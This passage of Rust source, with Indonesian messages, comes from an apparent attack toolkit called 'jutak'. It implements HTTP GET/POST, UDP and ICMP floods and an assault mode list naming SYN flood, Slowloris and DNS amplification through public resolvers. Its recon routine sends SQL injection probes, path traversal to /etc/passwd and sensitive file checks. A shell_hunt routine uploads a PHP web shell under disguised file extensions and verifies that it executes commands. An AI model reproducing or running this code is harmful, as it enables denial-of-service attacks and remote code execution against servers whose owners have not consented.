        let mut results = Vec::with_capacity(modes.len());
        let mut failures = Vec::new();
        // Bound the entire batch so a stalled socket or slow teardown cannot
        // freeze the assault loop past the configured stage duration.
        let batch_deadline = tokio::time::Instant::now()
            + Duration::from_millis(duration_ms)
                .saturating_add(timeout)
                .saturating_add(Duration::from_secs(10));
        loop {
            match tokio::time::timeout_at(batch_deadline, set.join_next()).await {
                Ok(Some(Ok((_, response)))) => results.push(response),
                Ok(Some(Err(err))) => failures.push(AssaultStageFailure {
                    stage: "vector".into(),
                    reason: format!("worker vektor berhenti: {err}"),
                }),
                Ok(None) => break,
                Err(_) => {
                    set.abort_all();
                    failures.push(AssaultStageFailure {
                        stage: "vector".into(),
                        reason: "batch vektor melewati batas waktu; sisa worker dihentikan".into(),
                    });
                    break;
                }
            }
        }
        (results, failures)
    }

    async fn probe_assault(&self, url: &Url, timeout: Duration) -> AssaultProbe {
        let mut probe = url.clone();
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|duration| duration.as_nanos())
            .unwrap_or_default();
        probe
            .query_pairs_mut()
            .append_pair("_jutak_live", &nonce.to_string());
        match self.http.get(probe).timeout(timeout).send().await {
            Ok(resp) => {
                let status = resp.status().as_u16();
                AssaultProbe {
                    down: status >= 500,
                    blocked: matches!(status, 401 | 403 | 405 | 429 | 451),
                    status: Some(status),
                    error: None,
                }
            }
            Err(err) => AssaultProbe {
                down: true,
                blocked: false,
                status: None,
                error: Some(err.to_string()),
            },
        }
    }

    #[allow(clippy::too_many_arguments)]
    async fn http_flood(
        &self,
        url: &Url,
        post: bool,
        path_override: Option<&str>,
        workers: usize,
        rate: u32,
        timeout: Duration,
        duration: Duration,
        metrics: Arc<Metrics>,
    ) -> Result<(), String> {
        let deadline = Instant::now() + duration;
        let per_worker_rate = if rate == 0 {
            0.0
        } else {
            rate as f64 / workers.max(1) as f64
        };
        let mut handles = Vec::with_capacity(workers);

        for worker in 0..workers {
            let client = self.http.clone();
            let mut base = url.clone();
            if let Some(path) = path_override.filter(|path| path.starts_with('/')) {
                base.set_path(path);
            }
            let m = metrics.clone();
            handles.push(tokio::spawn(async move {
                let referer = format!("{}/", base.origin().ascii_serialization());
                let mut seq = worker as u64 * 1_000_003;
                while Instant::now() < deadline {
                    seq = seq.wrapping_add(1);
                    let mut target = base.clone();
                    {
                        let mut pairs = target.query_pairs_mut();
                        pairs.append_pair("_jutak", &seq.to_string());
                    }

                    let body = if post {
                        format!("_jutak={seq}&q=test")
                    } else {
                        String::new()
                    };
                    m.bytes_sent.fetch_add(
                        (target.as_str().len() + 120 + body.len()) as u64,
                        Ordering::Relaxed,
                    );
                    let user_agent = USER_AGENTS[(seq as usize) % USER_AGENTS.len()];
                    let request = if post {
                        client
                            .post(target)
                            .header(CONTENT_TYPE, "application/x-www-form-urlencoded")
                            .header(USER_AGENT, user_agent)
                            .header(CACHE_CONTROL, "no-cache, no-store")
                            .header(REFERER, referer.clone())
                            .body(body)
                    } else {
                        client
                            .get(target)
                            .header(
                                ACCEPT,
                                "text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8",
                            )
                            .header(USER_AGENT, user_agent)
                            .header(CACHE_CONTROL, "no-cache, no-store")
                            .header(REFERER, referer.clone())
                    };

                    match request.timeout(timeout).send().await {
                        Ok(resp) => {
                            let status = resp.status().as_u16();
                            m.sent.fetch_add(1, Ordering::Relaxed);
                            m.record_status(status);
                            match resp.bytes().await {
                                Ok(body) => {
                                    m.bytes_received
                                        .fetch_add(body.len() as u64, Ordering::Relaxed);
                                }
                                Err(_) => {
                                    m.errors.fetch_add(1, Ordering::Relaxed);
                                }
                            }
                        }
                        Err(_) => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                    }

                    if per_worker_rate > 0.0 {
                        tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate)).await;
                    }
                }
            }));
        }

        for handle in handles {
            let _ = handle.await;
        }
        Ok(())
    }

    async fn recon(&self, url: &Url, timeout: Duration) -> Vec<ReconFinding> {
        let mut findings = Vec::new();
        let base = url.clone();

        // 1. Error-based SQL injection probe. Uses a harmless quote and a
        //    tautology; no data is written or dropped.
        let probes = ["'", "' OR '1'='1", "\"", "') OR ('1'='1"];
        let mut sqli_hits = 0;
        for probe in probes {
            let mut target = base.clone();
            target.query_pairs_mut().append_pair("jutak_probe", probe);
            if let Ok(resp) = self.http.get(target.clone()).timeout(timeout).send().await {
                let status = resp.status().as_u16();
                let body = resp.text().await.unwrap_or_default();
                let lowered = body.to_ascii_lowercase();
                let hit = status >= 500
                    || lowered.contains("sql syntax")
                    || lowered.contains("mysql")
                    || lowered.contains("postgresql")
                    || lowered.contains("sqlite")
                    || lowered.contains("unclosed quotation")
                    || lowered.contains("odbc");
                if hit {
                    sqli_hits += 1;
                    findings.push(ReconFinding {
                        kind: "sqli_error".into(),
                        severity: "warn".into(),
                        detail: format!(
                            "Respons terhadap probe {probe:?} mengandung error SQL/status {status}."
                        ),
                        url: Some(target.to_string()),
                        status: Some(status),
                    });
                }
            }
        }
        if sqli_hits == 0 {
            findings.push(ReconFinding {
                kind: "sqli_error".into(),
                severity: "info".into(),
                detail: "Tidak ada error SQL terdeteksi (belum tentu aman; perlu uji manual)."
                    .into(),
                url: Some(base.to_string()),
                status: None,
            });
        }

        // 2. Directory traversal / sensitive file exposure.
        let checks: [(&str, &str); 8] = [
            ("/.env", "dotenv"),
            ("/.git/config", "git_config"),
            ("/config.php.bak", "config_backup"),
            ("/backup.zip", "backup_archive"),
            ("/robots.txt", "robots"),
            ("/sitemap.xml", "sitemap"),
            ("/phpinfo.php", "phpinfo"),
            ("/server-status", "server_status"),
        ];
        for (path, kind) in checks {
            let mut target = base.clone();
            target.set_path(path);
            target.set_query(None);
            if let Ok(resp) = self.http.get(target.clone()).timeout(timeout).send().await {
                let status = resp.status().as_u16();
                if matches!(status, 200 | 401 | 403) && status != 404 {
                    let interesting = status == 200;
                    if interesting {
                        findings.push(ReconFinding {
                            kind: kind.to_string(),
                            severity: if status == 200 { "warn" } else { "info" }.into(),
                            detail: format!("{path} dapat diakses (HTTP {status})."),
                            url: Some(target.to_string()),
                            status: Some(status),
                        });
                    }
                }
            }
        }

        // 3. Directory traversal (read-only; no file is modified).
        let mut traversal = base.clone();
        traversal
            .query_pairs_mut()
            .append_pair("jutak_path", "../../../../etc/passwd");
        if let Ok(resp) = self
            .http
            .get(traversal.clone())
            .timeout(timeout)
            .send()
            .await
        {
            let status = resp.status().as_u16();
            let body = resp.text().await.unwrap_or_default();
            let looks_like_passwd = body.contains("root:x:0:0") || body.contains("root:*:0:0");
            let looks_like_winini = body.contains("[fonts]") || body.contains("[extensions]");
            if looks_like_passwd || looks_like_winini {
                findings.push(ReconFinding {
                    kind: "directory_traversal".into(),
                    severity: "warn".into(),
                    detail: "Parameter meneruskan path traversal sampai ke file sistem.".into(),
                    url: Some(traversal.to_string()),
                    status: Some(status),
                });
            }
        }

        // 4. Directory listing.
        if let Ok(resp) = self.http.get(base.clone()).timeout(timeout).send().await {
            let body = resp.text().await.unwrap_or_default().to_ascii_lowercase();
            if body.contains("index of /") || body.contains("<title>directory listing") {
                findings.push(ReconFinding {
                    kind: "directory_listing".into(),
                    severity: "warn".into(),
                    detail: "Server menampilkan directory listing.".into(),
                    url: Some(base.to_string()),
                    status: None,
                });
            }
        }

        if findings.is_empty() {
            findings.push(ReconFinding {
                kind: "summary".into(),
                severity: "info".into(),
                detail: "Tidak ada temuan mencolok dari probe non-destruktif.".into(),
                url: None,
                status: None,
            });
        }
        findings
    }

    /// Best-effort web-shell acquisition.
    ///
    /// Steps: fingerprint the tech, find an upload form (or common upload
    /// endpoints), POST a tiny PHP shell with several field/extension
    /// combinations, then probe predictable upload directories and the path
    /// echoed by the upload response. A candidate counts as a shell only when
    /// requesting it with `?c=` returns the execution marker.
    async fn shell_hunt(&self, url: &Url, timeout: Duration) -> Vec<ReconFinding> {
        let mut findings = Vec::new();
        let mut base = url.clone();
        let attempt_timeout = timeout.clamp(Duration::from_millis(1_500), Duration::from_secs(4));

        let mut tech = String::new();
        let mut body = String::new();
        if let Ok(resp) = self.http.get(base.clone()).timeout(timeout).send().await {
            base = resp.url().clone();
            if let Some(value) = resp
                .headers()
                .get("x-powered-by")
                .and_then(|value| value.to_str().ok())
            {
                tech.push_str(value);
            }
            if let Some(value) = resp
                .headers()
                .get(reqwest::header::SERVER)
                .and_then(|value| value.to_str().ok())
            {
                if !tech.is_empty() {
                    tech.push(' ');
                }
                tech.push_str(value);
            }
            body = resp.text().await.unwrap_or_default();
        }

        let lowered = body.to_ascii_lowercase();
        let lower_tech = tech.to_ascii_lowercase();
        let looks_php = lowered.contains(".php")
            || lower_tech.contains("php")
            || lowered.contains("phpsessid")
            || lowered.contains("wp-content");
        let looks_wordpress = lower_tech.contains("wordpress")
            || lowered.contains("wp-content")
            || lowered.contains("wp-json");
        if looks_php {
            findings.push(ReconFinding {
                kind: "tech_php".into(),
                severity: "info".into(),
                detail: if tech.is_empty() {
                    "Target tampak memakai PHP; kandidat upload shell disiapkan.".into()
                } else {
                    format!("Target tampak memakai PHP ({tech}); kandidat upload shell disiapkan.")
                },
                url: Some(base.to_string()),
                status: None,
            });
        }
        if looks_wordpress {
            findings.push(ReconFinding {
                kind: "tech_wordpress".into(),
                severity: "info".into(),
                detail: "WordPress terdeteksi; direktori wp-content/uploads ikut diprobe.".into(),
                url: Some(base.to_string()),
                status: None,
            });
        }

        let file_fields = extract_file_input_names(&body);
        let has_file_input = !file_fields.is_empty()
            || lowered.contains("multipart/form-data")
            || lowered.contains("type=\"file\"")
            || lowered.contains("type='file'");
        let hidden_fields = extract_hidden_fields(&body);
        let mut field_candidates = file_fields.clone();
        for fallback in ["file", "upload", "userfile", "image"] {
            if !field_candidates.iter().any(|field| field == fallback) {
                field_candidates.push(fallback.to_string());
            }
        }
        field_candidates.truncate(3);

        let mut endpoints = extract_form_actions(&body, &base);
        if endpoints.is_empty() {
            for path in [
                "/upload.php",
                "/upload",
                "/api/upload",
                "/file/upload",
                "/uploads/upload.php",
                "/admin/upload",
            ] {
                if let Ok(mut candidate) = base.join(path) {
                    candidate.set_query(None);
                    endpoints.push(candidate);
                }
            }
        }
        // Keep the form action first, but always add generic endpoints as a
        // fallback so a stale action attribute cannot hide a working uploader.
        for path in ["/upload.php", "/api/upload", "/file/upload"] {
            if let Ok(mut candidate) = base.join(path) {
                candidate.set_query(None);
                if !endpoints
                    .iter()
                    .any(|url| url.as_str() == candidate.as_str())
                {
                    endpoints.push(candidate);
                }
            }
        }
        endpoints.truncate(6);

        if has_file_input {
            findings.push(ReconFinding {
                kind: "upload_form".into(),
                severity: "warn".into(),
                detail: format!(
                    "Form upload file terdeteksi (field: {}; {} hidden field).",
                    if file_fields.is_empty() {
                        "file".to_string()
                    } else {
                        file_fields.join(", ")
                    },
                    hidden_fields.len()
                ),
                url: endpoints.first().map(|action| action.to_string()),
                status: None,
            });
        }

        // The marker is echoed by PHP itself, so a successful probe proves
        // code execution even when `system()` is disabled by the host.
        let shell = "<?php if(isset($_REQUEST['c'])){ echo 'JUTAK:'; @system($_REQUEST['c']); echo ':JUTAK_SHELL_OK'; } if(isset($_REQUEST['cmd'])){ echo 'JUTAK:'; @system($_REQUEST['cmd']); echo ':JUTAK_SHELL_OK'; } ?>";
        let variants = [
            ("jutak.php", "application/octet-stream"),
            ("jutak_shell.php", "image/jpeg"),
            ("jutak.phtml", "text/plain"),
            ("jutak.php5", "application/octet-stream"),
        ];

        let mut attempts = Vec::new();
        for endpoint in &endpoints {
            for (name, content_type) in variants {
                for field in field_candidates.iter().take(2) {
                    attempts.push((
                        endpoint.clone(),
                        name.to_string(),
                        field.clone(),
                        content_type,
                    ));
                }
            }
        }
        attempts.truncate(36);

        let mut set = JoinSet::new();
        for (endpoint, name, field, content_type) in attempts {
            let client = self.http.clone();
            let payload = multipart_file_body_with_fields(
                &field,
                &name,
                shell.as_bytes(),
                content_type,
                &hidden_fields,
            );
            set.spawn(async move {
                let response = client
                    .post(endpoint.clone())
                    .header(
                        CONTENT_TYPE,
                        format!("multipart/form-data; boundary={MULTIPART_BOUNDARY}"),
                    )
                    .body(payload)
                    .timeout(attempt_timeout)
                    .send()
                    .await
                    .ok()?;
                let status = response.status().as_u16();
                let text = response.text().await.unwrap_or_default();
                Some((endpoint, name, status, text))
            });
        }

        let mut uploaded: Vec<String> = Vec::new();
        let mut candidate_urls: Vec<Url> = Vec::new();
        let mut upload_ok = false;
        while let Some(joined) = set.join_next().await {
            let Ok(Some((endpoint, name, status, text))) = joined else {
                continue;
            };
            if !matches!(status, 200 | 201 | 202 | 204 | 302 | 303) {
                continue;
            }
            upload_ok = true;
            if !uploaded.iter().any(|existing| existing == &name) {
                uploaded.push(name.clone());
            }
            if let Some(found) = find_uploaded_path(&text, &name, &endpoint)
                && !candidate_urls
                    .iter()
                    .any(|url| url.as_str() == found.as_str())
            {
                candidate_urls.push(found);
            }
        }

        if upload_ok {
            for candidate in shell_dir_candidates(&base, &uploaded, looks_wordpress) {
                if candidate_urls.len() >= 96 {
                    break;
                }
                if !candidate_urls
                    .iter()
                    .any(|url| url.as_str() == candidate.as_str())
                {
                    candidate_urls.push(candidate);
                }
            }
        }

        let verified_url = first_verified_shell(&self.http, candidate_urls, attempt_timeout).await;

        if let Some(shell_url) = verified_url {
            findings.push(ReconFinding {
                kind: "web_shell".into(),
                severity: "warn".into(),
                detail: format!(
                    "Shell tereksekusi: {shell_url} (uji dengan ?c=echo JUTAK_SHELL_OK)."
                ),
                url: Some(shell_url.to_string()),
                status: None,
            });
        } else if upload_ok {
            findings.push(ReconFinding {
                kind: "upload_accepted".into(),
                severity: "info".into(),
                detail: "Server menerima upload, tetapi lokasi file belum terverifikasi. Cek direktori upload secara manual.".into(),
                url: Some(base.to_string()),
                status: None,
            });
        } else {
            findings.push(ReconFinding {
                kind: "shell_summary".into(),
                severity: "info".into(),
                detail: "Tidak ada endpoint upload yang menerima shell; target mungkin memblokir upload atau bukan PHP.".into(),
                url: Some(base.to_string()),
                status: None,
            });
        }

        findings
    }
}

const MULTIPART_BOUNDARY: &str = "----JutakBoundary7MA4YWxkTrZu0gW";

#[cfg(test)]
fn multipart_file_body(field: &str, filename: &str, content: &[u8], content_type: &str) -> Vec<u8> {
    multipart_file_body_with_fields(field, filename, content, content_type, &[])
}

fn multipart_file_body_with_fields(
    field: &str,
    filename: &str,
    content: &[u8],
    content_type: &str,
    extra_fields: &[(String, String)],
) -> Vec<u8> {
    let mut body = Vec::with_capacity(content.len() + 256 + extra_fields.len() * 64);
    for (name, value) in extra_fields {
        body.extend_from_slice(
            format!(
                "--{MULTIPART_BOUNDARY}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n"
            )
            .as_bytes(),
        );
    }
    body.extend_from_slice(
        format!(
            "--{MULTIPART_BOUNDARY}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{filename}\"\r\nContent-Type: {content_type}\r\n\r\n"
        )
        .as_bytes(),
    );
    body.extend_from_slice(content);
    body.extend_from_slice(format!("\r\n--{MULTIPART_BOUNDARY}--\r\n").as_bytes());
    body
}

fn parse_attr_value(rest: &str) -> Option<String> {
    let quote = rest.chars().next()?;
    if quote == '"' || quote == '\'' {
        let inner = rest.get(1..)?;
        let end = inner.find(quote)?;
        Some(inner.get(..end)?.to_string())
    } else {
        let end = rest
            .find(|c: char| c.is_whitespace() || c == '>')
            .unwrap_or(rest.len());
        let value = rest.get(..end)?.trim();
        (!value.is_empty()).then(|| value.to_string())
    }
}

fn extract_attr(tag: &str, attr: &str) -> Option<String> {
    let lower = tag.to_ascii_lowercase();
    let mut search = 0usize;
    while let Some(relative) = lower.get(search..)?.find(attr) {
        let pos = search + relative;
        let boundary_ok = pos == 0
            || lower
                .as_bytes()
                .get(pos - 1)
                .is_some_and(|byte| byte.is_ascii_whitespace() || *byte == b'<' || *byte == b'/');
        if boundary_ok {
            let rest = tag.get(pos + attr.len()..)?;
            let rest = rest.trim_start();
            if let Some(value) = rest
                .strip_prefix('=')
                .and_then(|after_eq| parse_attr_value(after_eq.trim_start()))
            {
                return Some(value);
            }
        }
        search = pos + attr.len();
        if search >= lower.len() {
            break;
        }
    }
    None
}

fn extract_file_input_names(body: &str) -> Vec<String> {
    let lower = body.to_ascii_lowercase();
    let mut names = Vec::new();
    let mut search = 0usize;
    while let Some(relative) = lower.get(search..).and_then(|rest| rest.find("<input")) {
        let idx = search + relative;
        let end = lower
            .get(idx..)
            .and_then(|rest| rest.find('>'))
            .map(|offset| idx + offset)
            .unwrap_or(lower.len());
        let tag_lower = lower.get(idx..end).unwrap_or("");
        if (tag_lower.contains("type=\"file\"")
            || tag_lower.contains("type='file'")
            || tag_lower.contains("type=file"))
            && let Some(name) = extract_attr(body.get(idx..end).unwrap_or(""), "name")
            && !names.iter().any(|existing| existing == &name)
        {
            names.push(name);
        }
        search = end.saturating_add(1);
        if names.len() >= 4 {
            break;
        }
    }
    names
}

#[cfg(test)]
fn extract_file_input_name(body: &str) -> Option<String> {
    extract_file_input_names(body).into_iter().next()
}

fn extract_hidden_fields(body: &str) -> Vec<(String, String)> {
    let lower = body.to_ascii_lowercase();
    let mut fields: Vec<(String, String)> = Vec::new();
    let mut search = 0usize;
    while let Some(relative) = lower.get(search..).and_then(|rest| rest.find("<input")) {
        let idx = search + relative;
        let end = lower
            .get(idx..)
            .and_then(|rest| rest.find('>'))
            .map(|offset| idx + offset)
            .unwrap_or(lower.len());
        let tag_lower = lower.get(idx..end).unwrap_or("");
        if (tag_lower.contains("type=\"hidden\"")
            || tag_lower.contains("type='hidden'")
            || tag_lower.contains("type=hidden"))
            && let Some(name) = extract_attr(body.get(idx..end).unwrap_or(""), "name")
        {
            let value = extract_attr(body.get(idx..end).unwrap_or(""), "value").unwrap_or_default();
            if !name.is_empty() && !fields.iter().any(|(existing, _)| existing == &name) {
                fields.push((name, value));
            }
        }
        search = end.saturating_add(1);
        if fields.len() >= 16 {
            break;
        }
    }
    fields
}

fn extract_form_actions(body: &str, base: &Url) -> Vec<Url> {
    let lower = body.to_ascii_lowercase();
    let mut actions = Vec::new();
    let mut search = 0usize;
    while let Some(relative) = lower.get(search..).and_then(|rest| rest.find("<form")) {
        let idx = search + relative;
        let end = lower
            .get(idx..)
            .and_then(|rest| rest.find('>'))
            .map(|offset| idx + offset)
            .unwrap_or(lower.len());
        let tag = body.get(idx..end).unwrap_or("");
        if let Some(value) = extract_attr(tag, "action") {
            let trimmed = value.trim();
            if !trimmed.is_empty()
                && !trimmed.starts_with('#')
                && !trimmed.starts_with("javascript:")
                && !trimmed.starts_with("mailto:")
                && let Ok(joined) = base.join(trimmed)
                && !actions
                    .iter()
                    .any(|url: &Url| url.as_str() == joined.as_str())
            {
                actions.push(joined);
            }
        }
        search = end.saturating_add(1);
        if actions.len() >= 6 {
            break;
        }
    }
    actions
}

#[cfg(test)]
fn extract_form_action(body: &str, base: &Url) -> Option<Url> {
    extract_form_actions(body, base).into_iter().next()
}

/// Pull a path echoed by an upload response (JSON or HTML) back into a URL.
fn find_uploaded_path(body: &str, filename: &str, base: &Url) -> Option<Url> {
    let idx = body.find(filename)?;
    let bytes = body.as_bytes();
    let mut start = idx;
    while start > 0 {
        let byte = bytes[start - 1];
        if matches!(
            byte,
            b'"' | b'\'' | b' ' | b'\t' | b'\n' | b'\r' | b'(' | b'[' | b'{' | b'=' | b':'
        ) {
            break;
        }
        start -= 1;
    }
    let mut end = idx + filename.len();
    while end < bytes.len() {
        let byte = bytes[end];
        if matches!(
            byte,
            b'"' | b'\''
                | b' '
                | b'\t'
                | b'\n'
                | b'\r'
                | b')'
                | b']'
                | b'}'
                | b','
                | b';'
                | b'<'
                | b'>'
                | b'\\'
        ) {
            break;
        }
        end += 1;
    }
    let candidate = body.get(start..end)?.trim().replace("\\/", "/");
    if candidate.is_empty() {
        return None;
    }
    let candidate = if candidate.starts_with("//") {
        format!("https:{candidate}")
    } else {
        candidate
    };
    if candidate.starts_with("http://") || candidate.starts_with("https://") {
        Url::parse(&candidate).ok()
    } else {
        base.join(candidate.trim_start_matches('/')).ok()
    }
}

fn shell_dir_candidates(base: &Url, names: &[String], wordpress: bool) -> Vec<Url> {
    let dirs: &[&str] = &[
        "",
        "/uploads/",
        "/upload/",
        "/files/",
        "/media/",
        "/images/",
        "/assets/",
        "/tmp/",
        "/wp-content/uploads/",
    ];
    let mut candidates = Vec::new();
    for name in names.iter().take(3) {
        for dir in dirs {
            if let Ok(mut candidate) = base.join(&format!("{dir}{name}")) {
                candidate.set_query(None);
                candidates.push(candidate);
            }
        }
        if wordpress {
            for year in ["2025", "2026"] {
                for suffix in [
                    format!("/wp-content/uploads/{year}/{name}"),
                    format!("/uploads/{year}/{name}"),
                ] {
                    if let Ok(mut candidate) = base.join(&suffix) {
                        candidate.set_query(None);
                        candidates.push(candidate);
                    }
                }
            }
        }
    }
    candidates
}

async fn first_verified_shell(
    client: &Client,
    candidates: Vec<Url>,
    timeout: Duration,
) -> Option<Url> {
    let mut set = JoinSet::new();
    let mut seen = HashSet::new();
    for candidate in candidates {
        if !seen.insert(candidate.to_string()) {
            continue;
        }
        let client = client.clone();
        set.spawn(async move {
            let ok = verify_shell(&client, &candidate, timeout).await;
            (candidate, ok)
        });
    }

    let mut found = None;
    while let Some(joined) = set.join_next().await {
        if let Ok((candidate, true)) = joined {
            found = Some(candidate);
            set.abort_all();
            break;
        }
    }
    found
}

async fn verify_shell(client: &Client, url: &Url, timeout: Duration) -> bool {
    for param in ["c", "cmd"] {
        let mut probe = url.clone();
        probe
            .query_pairs_mut()
            .append_pair(param, "echo JUTAK_SHELL_OK");
        if let Ok(resp) = client.get(probe).timeout(timeout).send().await
            && resp.status().is_success()
            && resp
                .text()
                .await
                .map(|body| body.contains("JUTAK_SHELL_OK"))
                .unwrap_or(false)
        {
            return true;
        }
        if let Ok(resp) = client
            .post(url.clone())
            .form(&[(param, "echo JUTAK_SHELL_OK")])
            .timeout(timeout)
            .send()
            .await
            && resp.status().is_success()
            && resp
                .text()
                .await
                .map(|body| body.contains("JUTAK_SHELL_OK"))
                .unwrap_or(false)
        {
            return true;
        }
    }
    false
}

struct AssaultProbe {
    down: bool,
    blocked: bool,
    status: Option<u16>,
    error: Option<String>,
}

fn check_raw_socket(protocol: Protocol, label: &str) -> Result<(), String> {
    Socket::new(Domain::IPV4, Type::RAW, Some(protocol))
        .map(|_| ())
        .map_err(|e| format!("{label} raw socket (butuh CAP_NET_RAW/root): {e}"))
}

#[cfg(test)]
fn assault_modes(include_raw: bool, https: bool) -> Vec<AttackMode> {
    assault_modes_for(include_raw, include_raw, https)
}

fn assault_modes_for(include_raw: bool, raw_capable: bool, https: bool) -> Vec<AttackMode> {
    let mut modes = vec![
        AttackMode::HttpGetFlood,
        AttackMode::HttpPostFlood,
        AttackMode::Slowloris,
        AttackMode::TcpConnectFlood,
        AttackMode::UdpFlood,
    ];
    if https {
        modes.push(AttackMode::TlsFlood);
    }
    if include_raw && raw_capable {
        modes.extend([
            AttackMode::IcmpFlood,
            AttackMode::SynFlood,
            AttackMode::DnsAmplification,
        ]);
    }
    modes
}

fn assault_hold_modes(https: bool) -> Vec<AttackMode> {
    let mut modes = vec![
        AttackMode::HttpGetFlood,
        AttackMode::HttpPostFlood,
        AttackMode::TcpConnectFlood,
        AttackMode::Slowloris,
    ];
    if https {
        modes.push(AttackMode::TlsFlood);
    }
    modes
}

fn assault_options(mode: AttackMode, concurrency: usize) -> AttackOptions {
    match mode {
        AttackMode::Slowloris => AttackOptions {
            connections: Some(concurrency.clamp(8, MAX_WORKERS)),
            ..AttackOptions::default()
        },
        AttackMode::UdpFlood => AttackOptions {
            payload_bytes: Some(1_200),
            random_ports: Some(true),
            ..AttackOptions::default()
        },
        AttackMode::DnsAmplification => AttackOptions {
            resolvers: Some(vec![
                "1.1.1.1".into(),
                "8.8.8.8".into(),
                "9.9.9.9".into(),
                "208.67.222.222".into(),
            ]),
            qtype: Some(255),
            ..AttackOptions::default()
        },
        _ => AttackOptions::default(),
    }
}

fn accumulate_batch_results(
    batch: Vec<AttackRunResponse>,
    sent: &mut u64,
    bytes_sent: &mut u64,
    bytes_received: &mut u64,
    errors: &mut u64,
    status_counts: &mut BTreeMap<String, u64>,
    stage_failures: &mut Vec<AssaultStageFailure>,
) {
    for result in batch {
        *sent += result.sent;
        *bytes_sent += result.bytes_sent;
        *bytes_received += result.bytes_received;
        *errors += result.errors;
        for (status, count) in result.status_counts {
            *status_counts.entry(status).or_insert(0) += count;
        }
        if !result.ok && stage_failures.len() < 24 {
            let reason = result.error.clone().unwrap_or_else(|| {
                if result.notes.is_empty() {
                    format!("{} vektor gagal ({} error)", result.mode, result.errors)
                } else {
                    result.notes.join(" · ")
                }
            });
            stage_failures.push(AssaultStageFailure {
                stage: result.mode.clone(),
                reason,
            });
        }
    }
}

fn assault_failed(
    url: &str,
    cycles: usize,
    kind: String,
    message: String,
    started: Instant,
) -> AttackAssaultResponse {
    AttackAssaultResponse {
        ok: false,
        url: url.to_string(),
        status: "invalid".into(),
        target_ip: None,
        target_port: 0,
        cycles_run: 0,
        cycles_requested: cycles,
        vectors: 0,
        duration_ms: started.elapsed().as_millis() as u64,
        sent: 0,
        bytes_sent: 0,
        bytes_received: 0,
        errors: 0,
        status_counts: BTreeMap::new(),
        findings: Vec::new(),
        shells: Vec::new(),
        stage_failures: Vec::new(),
        notes: vec![message.clone()],
        last_status: None,
        last_error: Some(message),
        error: Some(kind),
    }
}

fn failed(
    url: &str,
    mode: AttackMode,
    duration: Duration,
    workers: usize,
    notes: Vec<String>,
    error_kind: Option<String>,
) -> AttackRunResponse {
    AttackRunResponse {
        ok: false,
        mode: mode.as_str().to_string(),
        url: url.to_string(),
        target_ip: None,
        target_port: 0,
        duration_ms: duration.as_millis() as u64,
        workers,
        sent: 0,
        bytes_sent: 0,
        bytes_received: 0,
        errors: 0,
        rate_per_sec: 0.0,
        status_counts: BTreeMap::new(),
        findings: Vec::new(),
        shells: Vec::new(),
        notes,
        error: error_kind,
    }
}

async fn resolve_single_ip(url: &Url) -> Option<IpAddr> {
    let host = url.host_str()?.trim();
    let port = url.port_or_known_default().unwrap_or(443);
    if let Ok(ip) = host.parse::<IpAddr>() {
        return Some(ip);
    }
    let resolved = tokio::net::lookup_host((host, port)).await.ok()?;
    let mut fallback = None;
    for addr in resolved {
        if is_public_ip(addr.ip()) {
            return Some(addr.ip());
        }
        fallback.get_or_insert(addr.ip());
    }
    fallback
}

async fn resolve_resolvers(raw: &[String]) -> Vec<SocketAddr> {
    let defaults = [
        "1.1.1.1:53",
        "8.8.8.8:53",
        "9.9.9.9:53",
        "208.67.222.222:53",
    ];
    let items: Vec<String> = if raw.is_empty() {
        defaults.iter().map(|s| s.to_string()).collect()
    } else {
        raw.iter()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .map(|s| {
                if s.contains(':') {
                    s
                } else {
                    format!("{s}:53")
                }
            })
            .collect()
    };

    let mut out = Vec::new();
    for item in items {
        if let Ok(addr) = item.parse::<SocketAddr>() {
            out.push(addr);
            continue;
        }
        if let Ok(mut addrs) = tokio::net::lookup_host(item.as_str()).await
            && let Some(addr) = addrs.find(|a| a.is_ipv4())
        {
            out.push(addr);
        }
    }
    out
}

fn udp_flood(
    target: SocketAddr,
    payload_len: usize,
    random_ports: bool,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = UdpSocket::bind("0.0.0.0:0").map_err(|e| format!("udp socket: {e}"))?;
    let payload = vec![0x4a_u8; payload_len];
    let mut rng = Rng::new(seed);
    let started = Instant::now();
    let mut sent = 0u64;
    while started.elapsed() < duration {
        let port = if random_ports {
            rng.range(1, 65_535) as u16
        } else {
            target.port()
        };
        let dest = SocketAddr::new(target.ip(), port);
        match socket.send_to(&payload, dest) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn icmp_flood(
    target: Ipv4Addr,
    payload_len: usize,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::ICMPV4))
        .map_err(|e| format!("icmp raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    let mut rng = Rng::new(seed ^ 0x1c4d);
    let started = Instant::now();
    let mut sent = 0u64;
    let dest = SocketAddr::new(IpAddr::V4(target), 0);
    let mut packet = vec![0u8; 8 + payload_len];
    while started.elapsed() < duration {
        let seq = sent as u16;
        packet[0] = 8; // echo request
        packet[1] = 0;
        packet[2] = 0;
        packet[3] = 0;
        packet[4..6].copy_from_slice(&(rng.next() as u16).to_be_bytes());
        packet[6..8].copy_from_slice(&seq.to_be_bytes());
        for (idx, byte) in packet[8..].iter_mut().enumerate() {
            *byte = (idx as u8).wrapping_mul(31).wrapping_add(seed as u8);
        }
        let sum = checksum(&packet);
        packet[2..4].copy_from_slice(&sum.to_be_bytes());

        match socket.send_to(&packet, &socket2::SockAddr::from(dest)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
